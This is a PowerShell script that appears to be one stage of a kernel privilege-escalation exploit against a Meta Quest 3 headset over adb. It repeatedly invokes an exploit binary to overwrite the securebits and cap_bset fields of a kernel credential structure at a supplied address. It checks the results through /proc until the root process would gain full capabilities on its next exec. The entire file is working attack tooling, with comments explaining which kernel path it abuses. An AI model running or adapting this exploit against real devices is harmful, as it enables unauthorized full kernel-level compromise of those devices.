param(
  [Parameter(Mandatory = $true)][string]$CredHex,
  [Parameter(Mandatory = $true)][int]$HolderPid,
  [string]$Destructor = '0xffffffd8c68400c0',
  [string]$RemoteLog = '/data/local/tmp/bingsu_hold2.log',
  [int]$OuterRounds = 10,
  [int]$RunsPerRound = 5,
  [switch]$SkipSecurebits
)
$ErrorActionPreference = 'Continue'
$A = 'C:\Android\adb.exe'
$dev = $env:ANDROID_SERIAL
if (-not $dev) { throw 'Set ANDROID_SERIAL to the Quest 3 serial' }
$loop = Join-Path $PSScriptRoot 'loop_run1.ps1'

$cred = [Convert]::ToUInt64($CredHex, 16)
$boot0 = (& $A -s $dev shell 'cat /proc/sys/kernel/random/boot_id' 2>&1 | Out-String).Trim()
Write-Host "BOOT $boot0 cred=0x$('{0:x}' -f $cred) pid=$HolderPid"

function Get-Ids {
  $raw = (& $A -s $dev shell "cat /proc/$HolderPid/status" 2>&1 | Out-String)
  if ($raw -notmatch 'Uid:\s+(\d+)\s+(\d+)\s+(\d+)\s+(\d+)') { return $null }
  $u = @($Matches[1], $Matches[2], $Matches[3], $Matches[4] | ForEach-Object { [int]$_ })
  if ($raw -notmatch 'Gid:\s+(\d+)\s+(\d+)\s+(\d+)\s+(\d+)') { return $null }
  $g = @($Matches[1], $Matches[2], $Matches[3], $Matches[4] | ForEach-Object { [int]$_ })
  return [pscustomobject]@{ U = $u; G = $g }
}

function Get-Caps {
  $raw = (& $A -s $dev shell "cat /proc/$HolderPid/status" 2>&1 | Out-String)
  $caps = @{}
  foreach ($n in 'CapInh', 'CapPrm', 'CapEff', 'CapBnd', 'CapAmb') {
    if ($raw -match "(?m)^$n`:\s+([0-9a-fA-F]+)") {
      $caps[$n] = [Convert]::ToUInt64($Matches[1], 16)
    } else {
      return $null
    }
  }
  return $caps
}

function Get-Securebits {
  $raw = (& $A -s $dev shell "tail -n 120 $RemoteLog" 2>&1 | Out-String)
  $ms = [regex]::Matches($raw, 'SECUREBITS=(\d+)')
  if ($ms.Count -eq 0) { return -1 }
  return [int]$ms[$ms.Count - 1].Groups[1].Value
}

$ids = Get-Ids
if ($null -eq $ids -or ($ids.U -join ',') -ne '0,0,0,0' -or ($ids.G -join ',') -ne '0,0,0,0') {
  Write-Host "IDS_NOT_ZERO_ABORT uid=$($ids.U -join '/') gid=$($ids.G -join '/')"
  exit 2
}
Write-Host "IDS_ZERO uid=$($ids.U -join '/') gid=$($ids.G -join '/')"

$caps0 = Get-Caps
if ($null -eq $caps0) { Write-Host 'CAPS_UNREADABLE_ABORT'; exit 3 }
Write-Host ("CAPS_START Inh=0x{0:x} Prm=0x{1:x} Eff=0x{2:x} Bnd=0x{3:x} Amb=0x{4:x}" -f `
  $caps0['CapInh'], $caps0['CapPrm'], $caps0['CapEff'], $caps0['CapBnd'], $caps0['CapAmb'])

# Linux 5.10 handle_privileged_root(): on exec as euid 0 with
# !SECURE_NOROOT, permitted = old->cap_bset | old->cap_inheritable and
# effective is set.  Both old cap_bset and old cap_inheritable are written
# only here; cap_inheritable is already 0.  Two raw writes are enough.
# Do not write the individual permitted/effective/ambient fields: the exec
# recomputes them from the full bounding set.
$CAP_FULL = [uint64]4294967295
$CAP_MOD = [uint64]4294967296
$sb0 = Get-Securebits
Write-Host "SECUREBITS_START=$sb0"
if ($SkipSecurebits -and $sb0 -ne 0) {
  Write-Host 'SECUREBITS_NOT_ZERO_ABORT'; exit 15
}
$fields = @()
if (-not $SkipSecurebits) {
  $fields += @{ Name = 'securebits'; Off = 36; Kind = 'sec'; Current = [uint64]$sb0; Want = [uint64]0 }
}
$fields += @{ Name = 'cap_bset'; Off = 64; Kind = 'CapBnd'; Current = [uint64]$caps0['CapBnd']; Want = $CAP_FULL }

foreach ($f in $fields) {
  if ($f.Kind -ne 'sec' -and $f.Current -gt $CAP_FULL) {
    Write-Host "HIGH_CAP_WORD_UNEXPECTED $($f.Name)=0x$('{0:x}' -f $f.Current)"; exit 4
  }
  if ($f.Current -eq $f.Want) { Write-Host "SKIP $($f.Name) already-want"; continue }
  if ($f.Name -eq 'securebits' -and $f.Current -ne 47) {
    Write-Host "UNEXPECTED_START securebits=$($f.Current)"; exit 5
  }
  if ($f.Name -eq 'cap_bset' -and $f.Current -ne [uint64]$caps0['CapBnd']) {
    Write-Host "UNEXPECTED_START cap_bset=0x$('{0:x}' -f $f.Current)"; exit 5
  }
  $sub = ($f.Current + $CAP_MOD - $f.Want) % $CAP_MOD
  $addr = '0x{0:x}' -f ($cred + [uint64]$f.Off)
  Write-Host "FIELD $($f.Name) off=$($f.Off) addr=$addr current=0x$('{0:x}' -f $f.Current) want=0x$('{0:x}' -f $f.Want) sub=$sub"
  $done = $false
  for ($r = 1; $r -le $OuterRounds -and -not $done; $r++) {
    $bootNow = (& $A -s $dev shell 'cat /proc/sys/kernel/random/boot_id' 2>&1 | Out-String).Trim()
    if ($bootNow -ne $boot0) { Write-Host "BOOT_CHANGED $bootNow"; exit 6 }
    $ids = Get-Ids
    if ($null -eq $ids -or ($ids.U -join ',') -ne '0,0,0,0' -or ($ids.G -join ',') -ne '0,0,0,0') {
      Write-Host "IDS_CHANGED_ABORT uid=$($ids.U -join '/') gid=$($ids.G -join '/')"; exit 7
    }
    $tag = "bzcap_$($f.Name)_$r"
    Write-Host "ROUND $tag target=$addr"
    $out = & powershell -NoProfile -ExecutionPolicy Bypass -File $loop -Count $RunsPerRound -Base 380000 -TagPrefix $tag -Target $addr -Value $sub -Destructor $Destructor -Users 1 -Bin uar_exp_m16 2>&1 | Out-String
    ($out -split "`r?`n" | Where-Object { $_ -match '^\[' -or $_ -match 'OUTCOME|STOP' }) | ForEach-Object { Write-Host "  $_" }
    if ($out -match 'OUTCOME REBOOT') { Write-Host 'ABORT reboot'; exit 8 }
    if ($out -match 'OUTCOME ADB_LOST') { Write-Host 'ABORT adb lost'; exit 9 }
    if ($f.Kind -eq 'sec') {
      Start-Sleep -Milliseconds 2600
      $now = Get-Securebits
      Write-Host "  verify securebits=$now"
      if ($now -eq 0) { $done = $true }
      elseif ($now -ne 47) { Write-Host 'SECUREBITS_UNEXPECTED'; exit 10 }
    } else {
      Start-Sleep -Milliseconds 500
      $caps = Get-Caps
      if ($null -eq $caps) { Write-Host 'CAPS_UNREADABLE'; exit 11 }
      $now = $caps[$f.Kind]
      Write-Host ("  verify {0}=0x{1:x}" -f $f.Name, $now)
      if ($now -eq $f.Want) { $done = $true }
      elseif ($now -ne $f.Current) { Write-Host 'CAP_UNEXPECTED'; exit 12 }
    }
  }
  if (-not $done) { Write-Host "FAILED $($f.Name)"; exit 13 }
}

$caps = Get-Caps
$sb = Get-Securebits
Write-Host ("FINAL securebits={0} Inh=0x{1:x} Prm=0x{2:x} Eff=0x{3:x} Bnd=0x{4:x} Amb=0x{5:x}" -f `
  $sb, $caps['CapInh'], $caps['CapPrm'], $caps['CapEff'], $caps['CapBnd'], $caps['CapAmb'])
if ($sb -ne 0 -or [uint64]$caps['CapBnd'] -ne $CAP_FULL) {
  Write-Host 'FINAL_NOT_READY'; exit 14
}
Write-Host 'CAPS_READY - next exec at uid 0 will get full caps from cap_bset'
